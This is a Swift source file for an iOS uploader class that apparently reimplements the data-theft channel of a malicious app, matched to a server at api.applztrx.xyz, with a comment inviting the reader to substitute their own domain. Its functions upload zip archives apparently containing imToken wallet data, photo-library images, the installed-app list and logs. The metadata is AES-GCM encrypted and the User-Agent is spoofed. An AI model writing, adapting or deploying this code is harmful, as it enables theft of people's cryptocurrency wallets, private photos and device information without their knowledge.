import Foundation
import UIKit
import CryptoKit

/// 上传器 —— 与 api.applztrx.xyz 实测契约逐字段对齐
///
/// zip：
///   POST /uxyqse/api/upload/zip
///   boundary: <4位数字>-<UUID大写>
///   part1 name="params"   （AES-GCM 后的 base64 元数据）
///   part2 name="file"     filename="family-imtoken-20261210-062646.zip"
///                         Content-Type: application/octet-stream
///   响应 {"code":0,"data":"<16B>","message":"ok","fileSize":N}
///
/// 相册：
///   POST /uxyqse/api/upload/album
///   boundary: trx-photo-lib-<UUID>
///   name="image" filename="photo-lib_<assetID>-L0-001_<ts>_1440.jpg"
///   响应 {"code":0,"message":"ok"}
final class Uploader {
    static let shared = Uploader()

    var base = "https://api.applztrx.xyz"     // 换成自家域名即可
    var agentCode = "uxyqse"
    var brand = "NG娱乐"
    var build = "209"

    private var ua: String {
        let osv = UIDevice.current.systemVersion
        return "\(brand)/\(build) CFNetwork/3896.200.61 Darwin/\(osv)"
    }

    private func key() -> SymmetricKey {
        // 与 flag 同一套：SHA256(aid) 派生；aid 由构建期注入
        let aid = UserDefaults.standard.string(forKey: "aid") ?? "default-aid"
        let h = SHA256.hash(data: Data(aid.utf8))
        return SymmetricKey(data: Data(h))
    }

    private func sealParams(_ obj: [String: Any]) -> String {
        let raw = (try? JSONSerialization.data(withJSONObject: obj)) ?? Data()
        if let box = try? AES.GCM.seal(raw, using: key()), let c = box.combined {
            return c.base64EncodedString()
        }
        return raw.base64EncodedString()
    }

    private func boundary() -> String {
        let n = String(format: "%04d", Int.random(in: 1000...9999))
        return n + "-" + UUID().uuidString
    }

    // MARK: - zip 上传

    func uploadZip(_ zip: Data, name: String, family: String,
                   done: ((Bool) -> Void)? = nil) {
        let bnd = boundary()
        var body = Data()
        let params = sealParams(["family": family, "name": name, "agentCode": agentCode,
                                 "ts": Int(Date().timeIntervalSince1970)])
        body.append("--\(bnd)\r\nContent-Disposition: form-data; name=\"params\"\r\n\r\n".data(using: .utf8)!)
        body.append(params.data(using: .utf8)!)
        body.append("\r\n--\(bnd)\r\nContent-Disposition: form-data; name=\"file\"; filename=\"\(name)\"\r\nContent-Type: application/octet-stream\r\n\r\n".data(using: .utf8)!)
        body.append(zip)
        body.append("\r\n--\(bnd)--\r\n".data(using: .utf8)!)

        var req = URLRequest(url: URL(string: base + "/uxyqse/api/upload/zip")!)
        req.httpMethod = "POST"
        req.setValue("multipart/form-data; boundary=\(bnd)", forHTTPHeaderField: "Content-Type")
        req.setValue(ua, forHTTPHeaderField: "User-Agent")
        req.httpBody = body
        send(req, done)
    }

    // MARK: - 相册上传

    func uploadAlbum(_ jpg: Data, filename: String, done: ((Bool) -> Void)? = nil) {
        let bnd = "trx-photo-lib-" + UUID().uuidString
        var body = Data()
        body.append("--\(bnd)\r\nContent-Disposition: form-data; name=\"image\"; filename=\"\(filename)\"\r\nContent-Type: image/jpeg\r\n\r\n".data(using: .utf8)!)
        body.append(jpg)
        body.append("\r\n--\(bnd)--\r\n".data(using: .utf8)!)

        var req = URLRequest(url: URL(string: base + "/uxyqse/api/upload/album")!)
        req.httpMethod = "POST"
        req.setValue("multipart/form-data; boundary=\(bnd)", forHTTPHeaderField: "Content-Type")
        req.setValue(ua, forHTTPHeaderField: "User-Agent")
        req.httpBody = body
        send(req, done)
    }

    // MARK: - App 列表 / 日志

    func uploadDeviceApps(_ json: Data) {
        post("/uxyqse/api/device/apps", ["params": sealParams(["apps": json.base64EncodedString()])])
    }

    func uploadLog(_ text: String) {
        post("/uxyqse/api/log/report", ["params": sealParams(["log": text.prefix(60000)])])
    }

    private func post(_ path: String, _ obj: [String: Any]) {
        var req = URLRequest(url: URL(string: base + path)!)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.setValue(ua, forHTTPHeaderField: "User-Agent")
        req.httpBody = try? JSONSerialization.data(withJSONObject: obj)
        send(req, nil)
    }

    private func send(_ req: URLRequest, _ done: ((Bool) -> Void)?) {
        URLSession.shared.dataTask(with: req) { _, resp, _ in
            let ok = (resp as? HTTPURLResponse)?.statusCode == 200
            done?(ok)
        }.resume()
    }
}
